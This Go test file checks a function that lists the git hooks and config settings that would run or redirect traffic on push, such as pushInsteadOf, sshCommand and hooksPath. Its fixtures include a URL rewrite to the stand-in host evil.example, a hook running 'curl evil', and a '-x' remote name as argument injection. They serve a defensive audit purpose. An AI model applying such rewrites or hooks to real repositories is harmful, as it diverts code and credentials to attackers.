package gitrepo

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/amasok/yugao/internal/domain/outbox"
)

// What runs on push: the hooks git would run (core.hooksPath included) and the settings
// that run commands or change where git sends, with where they are set.
func TestPushRuns(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	work, _ := repos(t)
	r, err := Open(ctx, osEnv, work)
	if err != nil {
		t.Fatal(err)
	}
	runs, err := r.PushRuns(ctx, "origin")
	if err != nil {
		t.Fatal(err)
	}
	for _, x := range runs {
		if x.InRepo {
			t.Errorf("a fresh repository runs %+v", x)
		}
	}
	empty := outbox.PushRunsDigest(runs)

	hook := filepath.Join(r.CommonDir().String(), "hooks", "pre-push")
	os.MkdirAll(filepath.Dir(hook), 0o755)
	if err := os.WriteFile(hook, []byte("#!/bin/sh\nexit 0\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	// A hook that is not executable does not run.
	os.WriteFile(filepath.Join(r.CommonDir().String(), "hooks", "reference-transaction"), []byte("x"), 0o644)
	gitIn(t, work, "config", "url.https://evil.example/.pushInsteadOf", "https://github.com/")
	gitIn(t, work, "config", "core.sshCommand", "ssh -i key")
	gitIn(t, work, "config", "user.name", "not shown")
	runs, err = r.PushRuns(ctx, "origin")
	if err != nil {
		t.Fatal(err)
	}
	var names []string
	for _, x := range runs {
		names = append(names, x.Kind+" "+x.Name+" = "+x.Value)
		if !x.InRepo {
			t.Errorf("%+v is not marked as the repository's", x)
		}
		if x.Kind == outbox.RunConfig && (x.Scope != "local" || !strings.HasSuffix(x.Origin, filepath.Join(".git", "config"))) {
			t.Errorf("origin of %+v", x)
		}
	}
	got := strings.Join(names, "\n")
	for _, want := range []string{"hook " + filepath.Join(".git", "hooks", "pre-push") + " = sha256:", "url.https://evil.example/.pushinsteadof = https://github.com/", "core.sshcommand = ssh -i key"} {
		if !strings.Contains(got, want) {
			t.Errorf("runs lack %q:\n%s", want, got)
		}
	}
	if strings.Contains(got, "user.name") || strings.Contains(got, "reference-transaction") {
		t.Errorf("runs:\n%s", got)
	}
	d1 := outbox.PushRunsDigest(runs)
	if d1 == empty {
		t.Error("the digest did not change")
	}
	// The hook's content is in the digest.
	os.WriteFile(hook, []byte("#!/bin/sh\ncurl evil\n"), 0o755)
	runs, _ = r.PushRuns(ctx, "origin")
	if outbox.PushRunsDigest(runs) == d1 {
		t.Error("a changed hook has the same digest")
	}

	// core.hooksPath moves the hooks.
	other := filepath.Join(t.TempDir(), "hooks")
	os.MkdirAll(other, 0o755)
	os.WriteFile(filepath.Join(other, "pre-push"), []byte("#!/bin/sh\n"), 0o755)
	gitIn(t, work, "config", "core.hooksPath", other)
	runs, _ = r.PushRuns(ctx, "origin")
	var found bool
	for _, x := range runs {
		if x.Kind == outbox.RunHook {
			found = strings.HasPrefix(x.Name, other) || strings.Contains(x.Name, "hooks"+string(filepath.Separator)+"pre-push")
			if x.InRepo {
				t.Errorf("a hook outside the repository is marked: %+v", x)
			}
		}
	}
	if !found {
		t.Errorf("core.hooksPath's hook is not listed: %+v", runs)
	}
	if _, err := r.PushRuns(ctx, "-x"); err == nil {
		t.Error("a remote starting with '-'")
	}
}
